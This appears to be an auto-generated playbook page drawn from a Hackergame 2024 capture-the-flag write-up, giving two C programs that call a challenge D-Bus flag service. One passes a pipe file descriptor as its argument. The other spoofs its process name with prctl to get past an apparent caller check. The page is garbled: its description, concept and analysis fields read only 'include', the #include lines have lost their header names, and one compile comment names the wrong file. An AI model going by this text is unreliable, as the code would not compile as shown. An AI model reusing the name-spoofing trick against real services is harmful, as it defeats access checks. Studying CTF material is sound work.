# solve2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BBCF93331B03F53C`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Jemmy/不太分布式的软总线/solve2.c
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/不太分布式的软总线/solve2.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include  include  include  include

## Concept

include  include  include  include  include  include

## Objective

Use the documented solve2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve2
- miscellaneous
- solve3

## Phases

### analysis: Review the documented script

include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve2

Run the documented solve2 script with challenge-specific values.

```c
// gcc `pkg-config --cflags --libs dbus-1` solve1.c -ldbus-1 -o solve2

#include 
#include 
#include 
#include 
#include 

int main(){
    DBusConnection *connection;
    DBusMessage *message;
    DBusMessage *reply;
    DBusError error;
    int ret;

    // Initialize the errors
    dbus_error_init(&error);

    // Connect to the system bus
    connection = dbus_bus_get(DBUS_BUS_SYSTEM, &error);
    if (dbus_error_is_set(&error)) {
        fprintf(stderr, "Connection Error (%s)\n", error.message);
        dbus_error_free(&error);
        exit(1);
    }
    if (connection == NULL) {
        fprintf(stderr, "Connection is NULL\n");
        exit(1);
    }

    // Create a new method call message
    message = dbus_message_new_method_call("cn.edu.ustc.lug.hack.FlagService", "/cn/edu/ustc/lug/hack/FlagService", "cn.edu.ustc.lug.hack.FlagService", "GetFlag2");
    if (message == NULL) {
        fprintf(stderr, "Message Null\n");
        exit(1);
    }

    int pipefd[2];
    if (pipe(pipefd) == -1) {
        perror("pipe");
        return 1;
    }

    char const *arg = "Please give me flag2\n";
    write(pipefd[1], arg, strlen(arg));

    // Append argument to the message
    if (!dbus_message_append_args(message, DBUS_TYPE_UNIX_FD, &pipefd[0], DBUS_TYPE_INVALID)) {
        fprintf(stderr, "Out of memory!\n");
        exit(1);
    }

    // Send the message and wait for a reply
    reply = dbus_connection_send_with_reply_and_block(connection, message, -1, &error);
    if (dbus_error_is_set(&error)) {
        fprintf(stderr, "Error in reply (%s)\n", error.message);
        dbus_error_free(&error);
        exit(1);
    }

    // Print the reply
    if (reply) {
        const char *reply_string;
        if (dbus_message_get_args(reply, &error, DBUS_TYPE_STRING, &reply_string, DBUS_TYPE_INVALID)) {
            printf("Reply: %s\n", reply_string);
        } else {
            fprintf(stderr, "Failed to get reply arguments (%s)\n", error.message);
            dbus_error_free(&error);
        }
        dbus_message_unref(reply);
    }

    // Free the message
    dbus_message_unref(message);
    dbus_connection_unref(connection);
}
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

include  include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve3

Run the documented solve3 script with challenge-specific values.

```c
// gcc `pkg-config --cflags --libs dbus-1` solve3.c -ldbus-1 -o solve3

#include 
#include 
#include 
#include 
#include 
#include 

int main(){
    DBusConnection *connection;
    DBusMessage *message;
    DBusMessage *reply;
    DBusError error;
    int ret;

    // Change the process name
    if (prctl(PR_SET_NAME, "getflag3", 0, 0, 0) != 0) {
        perror("prctl");
        return 1;
    }

    // Initialize the errors
    dbus_error_init(&error);

    // Connect to the system bus
    connection = dbus_bus_get(DBUS_BUS_SYSTEM, &error);
    if (dbus_error_is_set(&error)) {
        fprintf(stderr, "Connection Error (%s)\n", error.message);
        dbus_error_free(&error);
        exit(1);
    }
    if (connection == NULL) {
        fprintf(stderr, "Connection is NULL\n");
        exit(1);
    }

    // Create a new method call message
    message = dbus_message_new_method_call("cn.edu.ustc.lug.hack.FlagService", "/cn/edu/ustc/lug/hack/FlagService", "cn.edu.ustc.lug.hack.FlagService", "GetFlag3");
    if (message == NULL) {
        fprintf(stderr, "Message Null\n");
        exit(1);
    }

    // Send the message and wait for a reply
    reply = dbus_connection_send_with_reply_and_block(connection, message, -1, &error);
    if (dbus_error_is_set(&error)) {
        fprintf(stderr, "Error in reply (%s)\n", error.message);
        dbus_error_free(&error);
        exit(1);
    }

    // Print the reply
    if (reply) {
        const char *reply_string;
        if (dbus_message_get_args(reply, &error, DBUS_TYPE_STRING, &reply_string, DBUS_TYPE_INVALID)) {
            printf("Reply: %s\n", reply_string);
        } else {
            fprintf(stderr, "Failed to get reply arguments (%s)\n", error.message);
            dbus_error_free(&error);
        }
        dbus_message_unref(reply);
    }

    // Free the message
    dbus_message_unref(message);
    dbus_connection_unref(connection);
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Jemmy/不太分布式的软总线/solve2.c`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/不太分布式的软总线/solve2.c
- Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/不太分布式的软总线/solve3.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
